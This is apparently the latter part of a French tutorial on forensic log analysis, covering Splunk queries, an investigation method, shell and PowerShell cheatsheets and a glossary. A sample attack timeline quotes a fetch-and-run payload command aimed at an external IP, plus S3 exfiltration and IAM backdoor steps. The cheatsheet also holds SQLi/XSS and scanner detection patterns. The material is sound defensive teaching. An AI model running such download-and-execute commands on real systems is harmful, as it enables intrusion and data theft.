index=linux sourcetype=syslog "Failed password"
  | stats count by src_ip
  | sort -count

# Top 10 des IPs avec le plus d'erreurs 404
index=web sourcetype=access_combined status=404
  | stats count by clientip
  | sort -count
  | head 10

# Détecter du brute force (>50 tentatives en 5 min)
index=linux "Failed password"
  | bucket _time span=5m
  | stats count by _time, src_ip
  | where count > 50

# Timeline d'un utilisateur
index=* user=alice.developer
  | sort _time
  | table _time, sourcetype, action, src_ip, dest

# Alerte sur suppression de logs Windows
index=windows EventCode=1102
  | eval message="ALERTE: Journal de sécurité effacé par " + User
```

---

## 10. Méthodologie d'investigation

### Les 5 questions d'une investigation par les logs

```
1. QUI     : Quel utilisateur / quelle IP ?
2. QUOI    : Quelle action a été réalisée ?
3. QUAND   : À quelle heure précise ?
4. OÙ      : Sur quel système / quelle ressource ?
5. COMMENT : Par quel vecteur / quelle technique ?
```

### La timeline : reconstruire l'attaque

L'objectif est de reconstituer une **timeline chronologique** des événements, en croisant plusieurs sources de logs.

```
EXEMPLE : Investigation d'une compromission

SOURCES CROISÉES :
  auth.log    : connexions SSH
  audit.log   : commandes exécutées
  nginx/access.log : requêtes web
  CloudTrail  : actions AWS

TIMELINE RECONSTRUITE :

03:14:22  [auth.log]    Brute force SSH depuis 185.220.101.42 (1847 tentatives)
03:27:55  [auth.log]    Connexion SSH réussie : user "deploy" depuis 185.220.101.42
03:27:58  [audit.log]   EXECVE: /usr/bin/id
03:28:01  [audit.log]   EXECVE: /usr/bin/uname -a
03:28:15  [audit.log]   EXECVE: /usr/bin/sudo /usr/bin/python3
03:28:16  [audit.log]   SESSION ROOT ouverte
03:28:20  [audit.log]   EXECVE: curl http://185.220.101.42/payload.sh
03:28:22  [audit.log]   EXECVE: bash /tmp/payload.sh
03:28:25  [CloudTrail]  ListBuckets depuis IP 185.220.101.42 (user: deploy_aws_key)
03:28:30  [CloudTrail]  GetObject: production-data/customers.csv (11 Mo)
03:28:35  [CloudTrail]  CreateUser: "backup-service" avec AdministratorAccess
03:29:00  [auth.log]    Connexion SSH fermée

CONCLUSION :
  → Brute force SSH réussi sur compte "deploy"
  → Escalade de privilèges via sudo python3
  → Téléchargement et exécution d'un payload
  → Énumération et exfiltration S3 (11 Mo de données clients)
  → Création d'un backdoor IAM (persistance)
  → Durée totale : ~2 minutes
```

### Processus d'investigation pas à pas

```
Étape 1 : Définir le périmètre temporel
  → Quand l'anomalie a-t-elle été détectée ?
  → Aller 30min / 1h en arrière pour voir les prémices

Étape 2 : Identifier la source initiale
  → Quelle IP / quel utilisateur est impliqué ?
  → Premier événement suspect ?

Étape 3 : Tracer les actions
  → Que s'est-il passé après l'intrusion initiale ?
  → Quels systèmes ont été touchés ?

Étape 4 : Évaluer l'impact
  → Des données ont-elles été exfiltrées ?
  → Des systèmes ont-ils été modifiés ?
  → Des comptes ont-ils été créés ?

Étape 5 : Documenter
  → Timeline précise avec sources
  → IOCs (IPs, hashes, domaines)
  → Actions de remédiation recommandées
```

---

## 11. Cheatsheet commandes

### Analyse rapide auth.log

```bash
# Brute force : IPs avec > 10 tentatives
grep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | awk '$1>10'

# Connexions SSH réussies
grep "Accepted" /var/log/auth.log | awk '{print $9, $11}'

# Commandes sudo exécutées
grep "COMMAND" /var/log/auth.log | awk -F'COMMAND=' '{print $2}'

# Utilisateurs inexistants ciblés
grep "Invalid user" /var/log/auth.log | awk '{print $8}' | sort | uniq -c | sort -rn
```

### Analyse rapide logs web

```bash
# Top 10 IPs
awk '{print $1}' access.log | sort | uniq -c | sort -rn | head 10

# Erreurs 500
grep '" 500 ' access.log | awk '{print $1, $7}'

# SQLi et XSS
grep -iE "union.*select|<script|../|\.env" access.log

# Scanners connus
grep -iE "sqlmap|nikto|nmap|dirbuster" access.log
```

### Event IDs Windows essentiels

```powershell
# Echecs de connexion
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 50

# Connexions réussies RDP
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} | Where-Object {$_.Message -match "Logon Type:.*10"}

# Nouveaux services
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} -MaxEvents 20

# Journal effacé (cover tracks)
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=1102}
```

### Analyse CloudTrail

```bash
# Actions d'un user
aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=USER | jq '.Events[].CloudTrailEvent | fromjson | {time:.eventTime, action:.eventName}'

# Suppressions
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteBucket

# AccessDenied (reconnaissance)
cat cloudtrail.json | jq 'select(.errorCode == "AccessDenied") | {time:.eventTime, user:.userIdentity.userName, action:.eventName}'
```

### Pipeline d'analyse universelle

```bash
# Pattern de base : filtrer → extraire → compter → trier
grep "PATTERN" fichier.log | awk '{print $COLONNE}' | sort | uniq -c | sort -rn | head 20

# Avec timestamp : filtrer une plage horaire
awk '$4 >= "[28/May/2026:14:00" && $4 <= "[28/May/2026:15:00"' access.log

# Croiser deux fichiers de logs
join <(sort auth.log) <(sort syslog) | grep "pattern"

# Logs JSON : filtrer et extraire
cat logs.json | jq 'select(.level == "ERROR") | {time: .timestamp, msg: .message}'
```

---

## 12. Glossaire

| Terme | Définition |
|-------|-----------|
| **auditd** | Démon d'audit du kernel Linux, trace les syscalls et accès fichiers |
| **CLF** | Common Log Format, format standard des logs web Apache/Nginx |
| **Correlation** | SIEM : relier plusieurs événements pour détecter une attaque |
| **Event ID** | Identifiant numérique d'un type d'événement Windows |
| **False Positive** | Alerte déclenchée à tort (comportement légitime détecté comme suspect) |
| **IOC** | Indicator of Compromise : IP, hash, domaine identifiant une compromission |
| **jq** | Outil CLI pour parser et filtrer le JSON |
| **Log Rotation** | Archivage et compression automatique des logs anciens (logrotate) |
| **Logon Type** | Champ Windows indiquant le mode de connexion (2=console, 3=réseau, 10=RDP) |
| **SIEM** | Security Information and Event Management : centralisation et corrélation des logs |
| **SPL** | Splunk Processing Language, langage de requête Splunk |
| **Syslog** | Protocole et format standard de logging Unix/Linux |
| **Sysmon** | Outil Sysinternals enrichissant les logs Windows |
| **Timeline** | Reconstruction chronologique des événements d'un incident |
| **TTY** | Terminal attaché à une session (utile pour identifier les sessions interactives) |
| **VPC Flow Logs** | Logs des flux réseau dans une infrastructure AWS |

---

*Dernière mise à jour : mai 2026. Couvre Linux, Windows, Web, Réseau et Cloud AWS.*
